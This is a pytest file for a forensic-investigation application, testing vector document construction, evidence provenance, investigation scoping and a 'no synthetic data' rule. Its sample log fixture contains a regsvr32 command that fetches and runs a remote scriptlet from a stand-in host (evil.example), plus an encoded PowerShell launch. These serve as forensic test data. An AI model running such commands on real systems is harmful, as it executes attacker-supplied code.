"""Phase 2.1 - vector document construction, provenance and "no synthetic data" tests.

Phase 1 records are created the only legitimate way: uploading real bytes through
the real API (parse -> normalize -> persist -> entity/relationship extraction),
then reading them back from the database. Nothing here inserts event rows by hand
except the explicit negative provenance tests, which build in-memory objects.
"""
import ast
import hashlib
import io
from pathlib import Path

import pytest
from pydantic import ValidationError

from app.database import SessionLocal
from app.models.entity import Entity
from app.models.evidence_file import EvidenceFile
from app.models.forensic_event import ForensicEvent
from app.models.relationship import Relationship
from app.schemas.vector_document import VectorDocument, make_document_id
from app.services.embedding_service import EmbeddingService
from app.services.vector_document_service import (
    EmptyEmbeddingTextError,
    ProvenanceError,
    build_documents_for_investigation,
    build_event_document,
    build_relationship_document,
    embed_documents,
)
from app.services.vector_text import event_to_text

LOG = (
    b"2026-02-04T09:00:00 HOST-E event_type=login_success user=erin source_ip=10.0.0.5\n"
    b"2026-02-04T09:01:00 HOST-E event_type=process_creation user=erin process=regsvr32.exe "
    b'parent_process=explorer.exe cmd="regsvr32.exe /s /u /i:http://evil.example/a.sct scrobj.dll"\n'
)
JSON_EVENTS = (
    b'[{"timestamp": "2026-02-01T10:00:00Z", "host": "HOST-A", "user": "alice", '
    b'"event_type": "process_creation", "process_name": "powershell.exe", '
    b'"parent_process": "winword.exe", "command_line": "powershell -enc AAAA", '
    b'"destination_ip": "203.0.113.9", "sha256": "deadbeef"}]'
)


@pytest.fixture()
def ingested(client, make_user, login):
    """(investigation_id, {filename: sha256}) after a real upload through the API."""
    user = make_user()
    headers = login(user.email)
    inv = client.post("/api/investigations", json={"case_name": "Vector Test"}, headers=headers)
    assert inv.status_code == 201, inv.text
    inv_id = inv.json()["id"]
    sha = {}
    for name, content in (("events.log", LOG), ("events.json", JSON_EVENTS)):
        r = client.post(
            f"/api/investigations/{inv_id}/evidence/upload",
            files={"file": (name, io.BytesIO(content), "application/octet-stream")},
            headers=headers,
        )
        assert r.status_code in (200, 201), r.text
        sha[name] = hashlib.sha256(content).hexdigest()
    return inv_id, sha


@pytest.fixture()
def db():
    s = SessionLocal()
    try:
        yield s
    finally:
        s.close()


def _events(db, inv_id):
    return db.query(ForensicEvent).filter_by(investigation_id=inv_id).all()


# 7. a real Phase 1 event becomes a vector document -------------------------- #
def test_real_event_becomes_vector_document(db, ingested):
    inv_id, _ = ingested
    event = next(e for e in _events(db, inv_id) if e.command_line and "regsvr32" in e.command_line)
    doc = build_event_document(event, db.get(EvidenceFile, event.evidence_file_id))
    assert doc.source_type == "forensic_event" and doc.source_id == event.id
    assert doc.event_id == event.id
    assert doc.document_id == make_document_id(inv_id, "forensic_event", event.id)
    assert not doc.is_embedded


def test_text_contains_only_real_event_fields(db, ingested):
    inv_id, _ = ingested
    event = next(e for e in _events(db, inv_id) if e.command_line and "regsvr32" in e.command_line)
    text = event_to_text(event)
    assert f"host: {event.host}" in text and f"user: {event.user}" in text
    assert f"command_line: {event.command_line}" in text
    assert f"event_type: {event.event_type}" in text
    # Absent fields are omitted, not emitted blank or invented.
    assert event.destination_ip is None and "destination_ip" not in text
    assert "hashes" not in text and "protocol" not in text
    # No derived triage output and no narrative.
    for forbidden in ("severity", "risk_score", "matched_rules", "attacker", "executed", "malicious"):
        assert forbidden not in text
    # Every line is a "label: value" restatement of a stored field.
    assert all(": " in line for line in text.splitlines())


def test_text_is_deterministic_and_includes_hashes(db, ingested):
    inv_id, _ = ingested
    event = next(e for e in _events(db, inv_id) if e.hashes)
    assert event_to_text(event) == event_to_text(event)
    assert "hashes: " in event_to_text(event)
    assert list(event.hashes.values())[0] in event_to_text(event)


# 8. provenance ---------------------------------------------------------------- #
def test_event_document_provenance_chain(db, ingested):
    inv_id, sha = ingested
    for event in _events(db, inv_id):
        doc = build_event_document(event, db.get(EvidenceFile, event.evidence_file_id))
        evidence = db.get(EvidenceFile, doc.evidence_id)
        assert doc.evidence_id == event.evidence_file_id
        assert doc.evidence_sha256 == evidence.sha256 == sha[evidence.original_filename]
        assert doc.source_file == event.source_file
        assert doc.raw_event_id == event.raw_event_id
        assert doc.event_timestamp == event.timestamp
        assert doc.text_sha256 == hashlib.sha256(doc.text.encode()).hexdigest()
        # The raw payload is NOT duplicated onto the vector document.
        assert "raw_event" not in doc.model_dump()


def test_relationship_documents_trace_to_event_and_evidence(db, ingested):
    inv_id, _ = ingested
    result = build_documents_for_investigation(db, inv_id)
    rel_docs = [d for d in result.documents if d.source_type == "relationship"]
    assert rel_docs, "extraction should have produced relationships from the uploaded events"
    for d in rel_docs:
        rel = db.get(Relationship, d.relationship_id)
        event = db.get(ForensicEvent, rel.source_event_id)
        assert d.event_id == event.id and d.evidence_id == event.evidence_file_id
        assert set(d.related_entity_ids) == {rel.source_entity_id, rel.target_entity_id}
        src, tgt = db.get(Entity, rel.source_entity_id), db.get(Entity, rel.target_entity_id)
        assert f"{src.entity_type} {src.name}" in d.text and f"{tgt.entity_type} {tgt.name}" in d.text


def test_every_document_is_traceable_no_orphans(db, ingested):
    inv_id, _ = ingested
    result = build_documents_for_investigation(db, inv_id)
    assert result.documents
    for d in result.documents:
        assert d.evidence_id and d.evidence_sha256 and d.event_id
        assert db.get(EvidenceFile, d.evidence_id) is not None
        assert db.get(ForensicEvent, d.event_id) is not None


def test_event_without_evidence_is_refused_not_orphaned(db, ingested):
    inv_id, _ = ingested
    event = _events(db, inv_id)[0]
    detached = ForensicEvent(id=event.id, investigation_id=inv_id, evidence_file_id=None, host="H")
    with pytest.raises(ProvenanceError):
        build_event_document(detached, None)
    with pytest.raises(ProvenanceError):
        build_event_document(event, None)  # evidence row not supplied


def test_evidence_from_another_investigation_is_refused(db, ingested):
    inv_id, _ = ingested
    event = _events(db, inv_id)[0]
    evidence = db.get(EvidenceFile, event.evidence_file_id)
    foreign = EvidenceFile(
        id=evidence.id, investigation_id="some-other-investigation", sha256=evidence.sha256,
        uploaded_by_id=evidence.uploaded_by_id, original_filename="x", stored_path="x", file_type="log", size_bytes=1,
    )
    with pytest.raises(ProvenanceError):
        build_event_document(event, foreign)


def test_event_with_no_embeddable_fields_is_reported_not_faked(db, ingested):
    inv_id, _ = ingested
    event = _events(db, inv_id)[0]
    blank = ForensicEvent(id="blank-event", investigation_id=inv_id, evidence_file_id=event.evidence_file_id, hashes={})
    with pytest.raises(EmptyEmbeddingTextError):
        build_event_document(blank, db.get(EvidenceFile, event.evidence_file_id))


def test_relationship_without_source_event_is_refused(db, ingested):
    inv_id, _ = ingested
    rel = db.query(Relationship).filter_by(investigation_id=inv_id).first()
    src, tgt = db.get(Entity, rel.source_entity_id), db.get(Entity, rel.target_entity_id)
    detached = Relationship(
        id=rel.id, investigation_id=inv_id, source_entity_id=src.id, target_entity_id=tgt.id,
        relationship_type=rel.relationship_type, source_event_id=None,
    )
    with pytest.raises(ProvenanceError):
        build_relationship_document(detached, src, tgt, None, None)


def test_vector_document_rejects_tampering():
    base = dict(
        document_id=make_document_id("inv", "forensic_event", "ev"), investigation_id="inv",
        source_type="forensic_event", source_id="ev", event_id="ev", evidence_id="evd",
        evidence_sha256="ab" * 32, text="host: H", text_sha256=hashlib.sha256(b"host: H").hexdigest(),
    )
    VectorDocument(**base)
    for bad in (
        {"evidence_id": None}, {"event_id": "other"}, {"text_sha256": "0" * 64},
        {"document_id": "not-deterministic"}, {"embedding": [0.1, 0.2]},
        {"embedding": [0.1], "embedding_model": "m", "embedding_dimension": 2, "embedded_at": "2026-01-01T00:00:00Z"},
    ):
        with pytest.raises(ValidationError):
            VectorDocument(**{**base, **bad})


# 9. investigation id preserved -------------------------------------------------- #
def test_investigation_id_is_preserved_and_scoped(client, make_user, login, db, ingested):
    inv_id, _ = ingested
    result = build_documents_for_investigation(db, inv_id)
    assert result.documents and {d.investigation_id for d in result.documents} == {inv_id}

    # A second, separate investigation never leaks into the first one's documents.
    headers = login(make_user().email)
    other = client.post("/api/investigations", json={"case_name": "Other"}, headers=headers).json()["id"]
    client.post(
        f"/api/investigations/{other}/evidence/upload",
        files={"file": ("o.log", io.BytesIO(LOG), "application/octet-stream")}, headers=headers,
    )
    other_docs = build_documents_for_investigation(db, other).documents
    assert other_docs and {d.investigation_id for d in other_docs} == {other}
    assert not {d.document_id for d in other_docs} & {d.document_id for d in result.documents}


def test_build_is_deterministic(db, ingested):
    inv_id, _ = ingested
    a = build_documents_for_investigation(db, inv_id).documents
    b = build_documents_for_investigation(db, inv_id).documents
    assert [(d.document_id, d.text_sha256) for d in a] == [(d.document_id, d.text_sha256) for d in b]


# End to end with the embedding service ----------------------------------------- #
def test_embed_documents_stamps_model_and_dimension(db, ingested, tiny_model_dir):
    inv_id, _ = ingested
    svc = EmbeddingService(model_name=tiny_model_dir, device="cpu", batch_size=4)
    docs = build_documents_for_investigation(db, inv_id).documents
    embedded = embed_documents(docs, svc)
    assert [d.document_id for d in embedded] == [d.document_id for d in docs]
    for d in embedded:
        assert d.is_embedded and d.embedding_model == tiny_model_dir
        assert d.embedding_dimension == svc.dimension == len(d.embedding)
        assert d.embedded_at is not None
    assert all(not d.is_embedded for d in docs)  # originals untouched


# 10. no synthetic production data ----------------------------------------------- #
def test_empty_investigation_yields_no_documents(client, make_user, login, db):
    headers = login(make_user().email)
    inv = client.post("/api/investigations", json={"case_name": "Empty"}, headers=headers).json()["id"]
    result = build_documents_for_investigation(db, inv)
    assert result.documents == [] and result.skipped == []


def test_building_documents_creates_no_phase1_records(db, ingested):
    inv_id, _ = ingested

    def counts():
        return tuple(db.query(m).filter_by(investigation_id=inv_id).count()
                     for m in (ForensicEvent, Entity, Relationship, EvidenceFile))

    before = counts()
    build_documents_for_investigation(db, inv_id)
    assert counts() == before and not db.new and not db.dirty


def test_runtime_embedding_modules_never_construct_or_write_forensic_records():
    """Static guard: the Phase 2.1 runtime modules never instantiate Phase 1 models or write to the DB."""
    app_dir = Path(__file__).resolve().parents[1] / "app"
    modules = [
        "services/embedding_service.py", "services/vector_text.py",
        "services/vector_document_service.py", "schemas/vector_document.py",
    ]
    forbidden_ctors = {"ForensicEvent", "Entity", "Relationship", "EvidenceFile", "Investigation"}
    forbidden_methods = {"add", "add_all", "merge", "delete", "commit", "flush", "execute", "bulk_save_objects"}
    for rel in modules:
        tree = ast.parse((app_dir / rel).read_text(encoding="utf-8"))
        for node in ast.walk(tree):
            if isinstance(node, ast.Call):
                fn = node.func
                if isinstance(fn, ast.Name):
                    assert fn.id not in forbidden_ctors, f"{rel} constructs {fn.id}"
                if isinstance(fn, ast.Attribute) and isinstance(fn.value, ast.Name) and fn.value.id in {"db", "session"}:
                    assert fn.attr not in forbidden_methods, f"{rel} calls {fn.value.id}.{fn.attr}"
